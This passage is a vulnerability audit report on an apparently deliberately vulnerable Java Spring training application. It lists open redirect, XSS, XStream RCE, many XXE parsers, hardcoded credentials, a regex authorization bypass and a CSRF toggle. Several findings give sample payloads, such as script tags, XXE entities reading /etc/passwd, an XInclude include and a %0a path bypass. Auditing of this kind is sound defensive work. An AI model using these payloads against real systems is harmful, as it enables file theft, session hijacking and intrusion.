- **Explanation**: `response.sendRedirect()` is called with the raw, user-supplied `url` parameter and no validation. A request to `/urlRedirect/sendRedirect?url=https://evil.com` produces a 302 redirect to an attacker-controlled destination. This is the classic open redirect: useful for phishing that displays the trusted domain in the link, and exploitable in chained attacks (e.g., stealing OAuth authorization codes via redirect_uri manipulation). The secure variant in this same file (`/sendRedirect/sec`, lines 81–92) shows the intended fix: validate with `SecurityUtil.checkURL` before redirecting.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unvalidated query parameter returned in response body
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned verbatim in the HTTP response body with no output encoding. Because the method returns `String` with `@ResponseBody`, Spring writes it as raw content (HTML/text), so a victim visiting `http://host:8080/xss/reflect?xss=<script>alert(1)</script>` (or an `<img onerror=...>` payload) executes attacker-controlled JavaScript in the context of the application origin. An attacker can deliver this URL to victims to steal cookies/tokens, perform actions as the victim, or redirect them — the classic reflected XSS impact.

### [HIGH] Stored XSS via attacker-controlled cookie value reflected on a second endpoint
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-79
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
```
- **Explanation**: The `store` endpoint writes the raw `xss` parameter into the user's `xss` cookie (persistent/stored step), and the `show` endpoint (line 57) later returns that cookie value verbatim in the response body with no encoding. An attacker can trick a victim into visiting `/xss/stored/store?xss=<script>...</script>` (or any auto-issuing-request vector, e.g., `<img src="/xss/stored/store?xss=<script>alert(1)</script>">` on any page), setting the poisoned cookie. The next time the victim (or any code rendering the response) hits `/xss/stored/show`, the injected script executes in the trusted application origin. This is a two-step/stored XSS: the payload persists in the cookie and triggers on a different endpoint than where it was injected, making it harder for victims to notice.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization leading to RCE
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28-29`
- **CWE**: CWE-502
- **Evidence**:
```
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled, unauthenticated request-body XML with `AnyTypePermission.ANY`, which disables XStream's type allow-list entirely. An attacker sends a POST to `/xstream` with `Content-Type: application/xml` containing a malicious object graph (e.g., a gadget chain such as `EventHandler`/`ProcessBuilder`-based payloads or dynamic-proxy converters, depending on the XStream version). During `fromXML()`, XStream instantiates and invokes arbitrary constructors/methods on the specified classes, resulting in unauthenticated remote code execution on the server. The impact is full compromise of the application host. Even on patched XStream versions, the `AnyTypePermission.ANY` grant bypasses the security framework that mitigates these gadgets, so the explicit permission is the root weakness.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) injection in `xmlReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The default `XMLReader` has external entities enabled. An attacker POSTs an XML document containing a DOCTYPE with an external entity (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to `/xxe/xmlReader/vuln`. The parser resolves the entity, allowing arbitrary local file reads, internal SSRF via `http://` URLs, and potential DoS via entity expansion ("billion laughs"). The parsed data can be exfiltrated via out-of-band (OOB) channels using external parameter entities pointing to attacker-controlled hosts.

### [HIGH] XML External Entity (XXE) injection in `SAXBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `org.jdom2.input.SAXBuilder` is instantiated with default settings (DTD/external entity processing enabled). Attackers POST to `/xxe/SAXBuilder/vuln` a crafted XML with external entities to read arbitrary files from the server, perform SSRF against internal services, or cause denial of service via entity expansion.

### [HIGH] XML External Entity (XXE) injection in `SAXReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j's `SAXReader` is created with default (insecure) configuration. A POST to `/xxe/SAXReader/vuln` with a document defining external entities causes the parser to fetch attacker-specified URIs — arbitrary file read (`file://`), SSRF (`http://`, `ftp://`), or DoS through recursive entity expansion.

### [HIGH] XML External Entity (XXE) injection in `SAXParser/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory.newInstance()` is used without disabling DTDs or external entities. An attacker posting a malicious XML to `/xxe/SAXParser/vuln` can read local files, scan internal networks (SSRF), or trigger DoS via entity expansion.

### [HIGH] XML External Entity (XXE) injection in `Digester/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Commons Digester's underlying SAX parser is not hardened. A POST to `/xxe/Digester/vuln` with a DOCTYPE containing external entities lets the attacker read arbitrary files or perform internal SSRF.

### [HIGH] XML External Entity (XXE) injection in `DocumentBuilder/vuln` with response reflection
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The DOM parser is created with default insecure settings and parses the raw request stream. Additionally, node names and text content are returned to the client (lines 245–255), making this an in-band (non-blind) XXE: an attacker POSTs `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>` to `/xxe/DocumentBuilder/vuln` and directly receives the file contents in the HTTP response.

### [HIGH] XInclude-based XXE in `DocumentBuilder/xinclude/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-293`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
```
- **Explanation**: XInclude is explicitly enabled while no hardening features are set. An attacker POSTs XML containing `<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" parse="text" href="file:///etc/passwd"/>` to `/xxe/DocumentBuilder/xinclude/vuln`, causing the parser to inline the contents of a local file or an internal URL, enabling file disclosure and SSRF.

### [HIGH] XML External Entity (XXE) injection in `XMLReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` obtained from an unhardened `SAXParser` processes external entities. A crafted POST to `/xxe/XMLReader/vuln` allows arbitrary file read, internal SSRF, or entity-expansion DoS.

### [HIGH] XML External Entity (XXE) injection in `DocumentHelper/vuln` (dom4j)
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` parses attacker-supplied XML with external entity resolution enabled (vulnerable in dom4j versions < 2.1.1). An attacker POSTs an XML with an external entity to `/xxe/DocumentHelper/vuln` to read local files or perform SSRF. Exploitability depends on the dom4j version in use; as noted in the code comment, the fix requires upgrading dom4j to ≥ 2.1.1, indicating the project ships a vulnerable version.

### [HIGH] XXE via Spring Data XMLBeam projection (CVE-2018-1259) in `/xxe/xmlbeam/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-423`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: The `@ProjectedPayload` XMLBeam projection deserializes the request body as XML without protection against external entities — this is CVE-2018-1259 in Spring Data Commons/XMLBeam. An attacker POSTs XML with an external entity defining `//userName` (e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><a><userName>&xxe;</userName></a>`), and the resolved entity value is reflected in the response ("hello, <file contents>!"), giving direct in-band arbitrary file read and SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection via Uploaded XLSX File
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint `/ooxml/readxlsx` parses a user-supplied `.xlsx` file (an OOXML zip archive containing XML parts such as `[Content_Types].xml`) using `XSSFWorkbook` without disabling external entity resolution or DTD processing. With vulnerable poi-ooxml versions (≤ 3.10, per the code's own documentation), an attacker crafts an XLSX whose embedded XML contains an external entity definition (e.g., in `[Content_Types].xml`). When the server parses the file, the XML parser resolves the entity, allowing the attacker to read arbitrary files from the server (e.g., `/etc/passwd`, application configuration files with credentials), perform SSRF against internal services, or, on some parsers, exfiltrate data via out-of-band (HTTP/FTP) channels. No authentication or access control is shown on the endpoint, so any unauthenticated user who can reach `/ooxml/readxlsx` can submit the malicious file and the parsed cell content (or error messages) may leak the exfiltrated data in the response. The fix is to upgrade poi-ooxml to ≥ 3.15 or explicitly harden XML parsing (disable DTDs/external entities).

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection via malicious XLSX upload
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:34-37`
- **CWE**: CWE-611
- **Evidence**:
```
    @PostMapping("/readxlsx")
    public void xllx_streamer_xxe(MultipartFile file) throws IOException {
        StreamingReader.builder().open(file.getInputStream());
    }
```
- **Explanation**: The endpoint passes a user-supplied file stream directly to `com.monitorjbl.xlsx.StreamingReader#open`. xlsx-streamer versions prior to 2.1.0 parse the embedded OOXML parts (e.g., `xl/workbook.xml`) with an XML parser that does not disable DTDs or external entities. An attacker uploads a crafted `.xlsx` (a ZIP containing XML with a malicious DOCTYPE, e.g. an external entity pointing to `file:///etc/passwd`, an internal HTTP endpoint, or an out-of-band attacker-controlled server). The parser resolves the entity, enabling arbitrary local file read, SSRF to internal services, and out-of-band data exfiltration. Impact is amplified because the endpoint is unauthenticated and the result of the parse is not required to be returned to the attacker for OOB exfiltration to work. Fix: upgrade xlsx-streamer to 2.1.0+ (which hardens XML parsing) or configure the underlying XML parser to forbid DTDs and external entities.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded in-memory credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: User credentials, including the `ADMIN` role, are hardcoded in source code. Anyone with access to the repository/artifact obtains valid administrative credentials, and the passwords cannot be rotated without redeploying the application. The passwords are also stored in plain text, so they are trivially recovered. Credentials should be externalized (e.g., environment variables/secrets manager) and encoded with `PasswordEncoder`.

### [HIGH] Authorization bypass of denied path via regex matcher (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```java
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: The code explicitly documents itself as the vulnerable pattern for CVE-2022-22978. `regexMatchers("/black_path.*")` relies on `RegexRequestMatcher`, where `.` does not match a URL-encoded newline. On affected Spring Security versions, an attacker can bypass the `denyAll()` rule by injecting a newline (e.g., `/black_path/%0a`) so the regex matcher fails while the servlet container still routes the request to the protected `/black_path` resource. This results in unauthorized access to a path that is supposed to be completely forbidden. The fix is to use `antMatchers` / `requestMatchers` (or upgrade Spring Security), and to ensure the dependency is not on a vulnerable version.

### [LOW] CSRF protection globally disableable via configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:53`
- **CWE**: CWE-352
- **Evidence**:
```java
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The CSRF request matcher unconditionally exempts every request when the `joychou.security.csrf.enabled` property is `false`, which is also the field's initialized default. A single configuration change (or misconfiguration during deployment) silently disables CSRF protection for the entire application, allowing cross-site state-changing requests against authenticated users. CSRF protection should not be a runtime toggle that turns validation off for all requests.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
